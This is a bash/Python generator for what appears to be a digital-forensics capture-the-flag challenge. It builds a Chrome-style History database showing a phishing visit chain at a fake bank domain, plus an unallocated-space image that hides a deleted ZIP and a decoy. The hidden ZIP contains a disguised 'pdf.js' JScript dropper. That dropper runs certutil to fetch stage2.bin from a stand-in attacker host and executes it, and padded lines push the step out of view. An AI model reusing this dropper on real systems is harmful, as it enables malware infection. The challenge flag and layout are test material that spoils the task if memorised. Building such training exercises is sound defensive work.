#!/usr/bin/env bash
# Builds a Chrome-style History database and a chunk of unallocated disk space
# (unalloc.bin) that still holds a deleted ZIP download plus a truncated decoy ZIP.
# Deterministic: fixed random seed and fixed ZIP timestamps, no network.
set -euo pipefail
umask 022
rm -f History unalloc.bin
python3 - <<'PY'
import hashlib, io, random, sqlite3, zipfile
from datetime import datetime, timezone

rnd = random.Random(20260304)


def make_zip(members):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data, when in members:
            zi = zipfile.ZipInfo(name, date_time=when)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = 0o644 << 16
            zi.create_system = 0
            z.writestr(zi, data)
    return buf.getvalue()


# ---------------- the malicious download ----------------
flag = "DHGH{" + "c4rv3d_fr0m_" + "unall0c4t3d}"
js = (
    "// Remittance advice viewer\n"
    "// build: " + flag + "\n"
    "var sh = new ActiveXObject('WScript.Shell');\n"
    "var u = 'http://' + 'akomabank-secure-login' + '.example/cdn/stage2.bin';\n"
    "var p = sh.ExpandEnvironmentStrings('%TEMP%') + '\\\\svc.exe';\n"
    + "".join("// pad %04d %s\n" % (i, "".join(rnd.choice("abcdef0123456789") for _ in range(40))) for i in range(60))
    + "sh.Run('cmd /c certutil -urlcache -f ' + u + ' ' + p + ' && ' + p, 0);\n"
)
note = ("Dear valued customer,\r\nPlease find attached the remittance advice for your "
        "transfer of GHS 48,750.00.\r\nAkoma Bank Treasury\r\n")
good = make_zip([
    ("Remittance_Advice_0304.pdf.js", js.encode(), (2026, 3, 3, 22, 41, 8)),
    ("README.txt", note.encode(), (2026, 3, 3, 22, 40, 2)),
])
good_sha = hashlib.sha256(good).digest()

# A decoy: an older, unrelated ZIP whose end was overwritten (no central directory).
old = make_zip([
    ("payslip_jan_2026.csv", ("staff_id,name,net_ghs\n" + "".join(
        "VC%03d,Staff %03d,%d.%02d\n" % (i, i, rnd.randrange(1800, 9000), rnd.randrange(100)) for i in range(1, 160))).encode(),
     (2026, 2, 1, 9, 0, 0)),
])
decoy = old[: len(old) // 2]

# ---------------- unallocated space ----------------
SIZE = 512 * 1024
blob = bytearray()
while len(blob) < SIZE:
    kind = rnd.random()
    if kind < 0.35:
        blob += bytes(rnd.randrange(256) for _ in range(rnd.randrange(512, 4096)))
    elif kind < 0.7:
        blob += b"\0" * rnd.randrange(512, 8192)
    else:
        words = ["invoice", "cocoa", "shipment", "Tema", "port", "bags", "grade", "Ho", "Volta",
                 "export", "licence", "COCOBOD", "weight", "kg", "GHS", "USD", "payment", "due"]
        blob += (" ".join(rnd.choice(words) for _ in range(rnd.randrange(50, 400))) + "\n").encode()
blob = blob[:SIZE]
DECOY_OFF, GOOD_OFF = 0x0B2C3, 0x31A47
blob[DECOY_OFF:DECOY_OFF + len(decoy)] = decoy
blob[GOOD_OFF:GOOD_OFF + len(good)] = good
for sig in (b"PK\x03\x04", b"PK\x05\x06", b"PK\x01\x02"):
    found, i = [], blob.find(sig)
    while i != -1:
        found.append(i)
        i = blob.find(sig, i + 1)
    assert all(DECOY_OFF <= f < DECOY_OFF + len(decoy) or GOOD_OFF <= f < GOOD_OFF + len(good) for f in found), sig
assert b"DHGH{" not in blob
with open("unalloc.bin", "wb") as f:
    f.write(blob)

# ---------------- Chrome-style History database ----------------
EPOCH = datetime(1601, 1, 1, tzinfo=timezone.utc)


def wk(s):
    d = datetime.strptime(s, "%Y-%m-%d %H:%M:%S").replace(tzinfo=timezone.utc)
    return int((d - EPOCH).total_seconds()) * 1_000_000 + rnd.randrange(0, 999_999)


db = sqlite3.connect("History")
db.executescript("""
CREATE TABLE meta(key LONGVARCHAR NOT NULL UNIQUE PRIMARY KEY, value LONGVARCHAR);
CREATE TABLE urls(id INTEGER PRIMARY KEY AUTOINCREMENT, url LONGVARCHAR, title LONGVARCHAR,
  visit_count INTEGER DEFAULT 0 NOT NULL, typed_count INTEGER DEFAULT 0 NOT NULL,
  last_visit_time INTEGER NOT NULL, hidden INTEGER DEFAULT 0 NOT NULL);
CREATE TABLE visits(id INTEGER PRIMARY KEY AUTOINCREMENT, url INTEGER NOT NULL, visit_time INTEGER NOT NULL,
  from_visit INTEGER, transition INTEGER DEFAULT 0 NOT NULL, segment_id INTEGER,
  visit_duration INTEGER DEFAULT 0 NOT NULL);
CREATE TABLE downloads(id INTEGER PRIMARY KEY, guid VARCHAR NOT NULL, current_path LONGVARCHAR NOT NULL,
  target_path LONGVARCHAR NOT NULL, start_time INTEGER NOT NULL, received_bytes INTEGER NOT NULL,
  total_bytes INTEGER NOT NULL, state INTEGER NOT NULL, danger_type INTEGER NOT NULL,
  interrupt_reason INTEGER NOT NULL, hash BLOB NOT NULL, end_time INTEGER NOT NULL, opened INTEGER NOT NULL,
  last_access_time INTEGER NOT NULL, referrer VARCHAR NOT NULL, site_url VARCHAR NOT NULL,
  tab_url VARCHAR NOT NULL, tab_referrer_url VARCHAR NOT NULL, mime_type VARCHAR(255) NOT NULL,
  original_mime_type VARCHAR(255) NOT NULL);
CREATE TABLE downloads_url_chains(id INTEGER NOT NULL, chain_index INTEGER NOT NULL, url LONGVARCHAR NOT NULL,
  PRIMARY KEY (id, chain_index));
""")
db.execute("INSERT INTO meta VALUES ('version', '67'), ('last_compatible_version', '16')")

LINK, TYPED, BOOKMARK, FORM, RELOAD = 0, 1, 2, 7, 8
CHAIN = 0x30000000  # chain start + end, as Chrome stores them
PH = "akomabank-secure-login.example"
visits = [
    # (time UTC, url, title, transition)
    ("2026-03-02 08:01:12", "https://mail.voltacocoa.example/inbox", "Inbox - Volta Cocoa Mail", TYPED),
    ("2026-03-02 08:15:40", "https://www.akomabank.example/business/login", "Akoma Bank Business - Sign in", BOOKMARK),
    ("2026-03-02 08:16:31", "https://www.akomabank.example/business/accounts", "Akoma Bank Business - Accounts", FORM),
    ("2026-03-02 10:22:05", "https://news.ghanadaily.example/business/cocoa-prices-march", "Cocoa prices rise again - Ghana Daily", LINK),
    ("2026-03-02 13:47:18", "https://portal.gra-taxes.example/vat/returns", "VAT returns - Tax portal", TYPED),
    ("2026-03-02 13:52:44", "https://portal.gra-taxes.example/vat/returns/download?period=2026-02", "VAT returns - Tax portal", LINK),
    ("2026-03-03 07:58:09", "https://mail.voltacocoa.example/inbox", "Inbox - Volta Cocoa Mail", TYPED),
    ("2026-03-03 09:30:51", "https://www.akomabank.example/business/login", "Akoma Bank Business - Sign in", BOOKMARK),
    ("2026-03-03 11:12:27", "https://shipping.tema-port.example/track?bl=TPX2026-1182", "Track shipment - Tema Port", LINK),
    ("2026-03-04 07:52:33", "https://mail.voltacocoa.example/inbox", "Inbox - Volta Cocoa Mail", TYPED),
    ("2026-03-04 08:17:52", f"http://{PH}/verify?ref=VC-55190", "Akoma Bank - Verify your account", LINK),
    ("2026-03-04 08:18:47", f"http://{PH}/login.php", "Akoma Bank Business - Sign in", LINK),
    ("2026-03-04 08:19:30", f"http://{PH}/otp.php", "Akoma Bank - Enter OTP", FORM),
    ("2026-03-04 08:20:11", f"http://{PH}/remittance", "Your remittance advice is ready", FORM),
    ("2026-03-04 08:24:02", "https://www.akomabank.example/business/login", "Akoma Bank Business - Sign in", TYPED),
    ("2026-03-04 09:05:44", "https://news.ghanadaily.example/", "Ghana Daily - News", TYPED),
    ("2026-03-04 14:31:16", f"http://{PH}/remittance", "Your remittance advice is ready", RELOAD),
    ("2026-03-05 08:02:57", "https://mail.voltacocoa.example/inbox", "Inbox - Volta Cocoa Mail", TYPED),
]
ids, prev = {}, None
for when, url, title, tr in visits:
    t = wk(when)
    if url not in ids:
        cur = db.execute("INSERT INTO urls(url, title, visit_count, typed_count, last_visit_time, hidden) VALUES (?,?,0,0,?,0)",
                         (url, title, t))
        ids[url] = cur.lastrowid
    uid = ids[url]
    db.execute("UPDATE urls SET visit_count = visit_count + 1, typed_count = typed_count + ?, last_visit_time = ? WHERE id = ?",
               (1 if tr == TYPED else 0, t, uid))
    cur = db.execute("INSERT INTO visits(url, visit_time, from_visit, transition, segment_id, visit_duration) VALUES (?,?,?,?,0,?)",
                     (uid, t, prev if tr in (LINK, FORM) and prev else 0, tr | CHAIN, rnd.randrange(2, 600) * 1_000_000))
    prev = cur.lastrowid

downloads = [
    (1, "2026-03-02 13:52:46", r"C:\Users\mawuli.agbeko\Downloads\VAT_Return_2026-02.pdf",
     "https://portal.gra-taxes.example/files/vat/VC-2026-02.pdf", "https://portal.gra-taxes.example/vat/returns",
     bytes(rnd.randrange(256) for _ in range(32)), 184_311, "application/pdf"),
    (2, "2026-03-03 11:13:02", r"C:\Users\mawuli.agbeko\Downloads\Bill_of_Lading_TPX2026-1182.pdf",
     "https://shipping.tema-port.example/docs/TPX2026-1182.pdf", "https://shipping.tema-port.example/track?bl=TPX2026-1182",
     bytes(rnd.randrange(256) for _ in range(32)), 96_502, "application/pdf"),
    (3, "2026-03-04 08:20:19", r"C:\Users\mawuli.agbeko\Downloads\Remittance_Advice_0304.zip",
     f"http://{PH}/files/Remittance_Advice_0304.zip", f"http://{PH}/remittance",
     good_sha, len(good), "application/zip"),
]
for did, when, path, url, ref, h, size, mime in downloads:
    t = wk(when)
    guid = "%08X-%04X-4%03X-%04X-%012X" % (rnd.getrandbits(32), rnd.getrandbits(16), rnd.getrandbits(12),
                                             0x8000 | rnd.getrandbits(14), rnd.getrandbits(48))
    db.execute("INSERT INTO downloads VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
               (did, guid, path, path, t, size, size, 1, 0, 0, h, t + 900_000, 1, t + 5_000_000, ref,
                ref.split("/")[0] + "//" + ref.split("/")[2] + "/", ref, "", mime, mime))
    db.execute("INSERT INTO downloads_url_chains VALUES (?,?,?)", (did, 0, url))
db.commit()
db.execute("VACUUM")
db.close()
PY
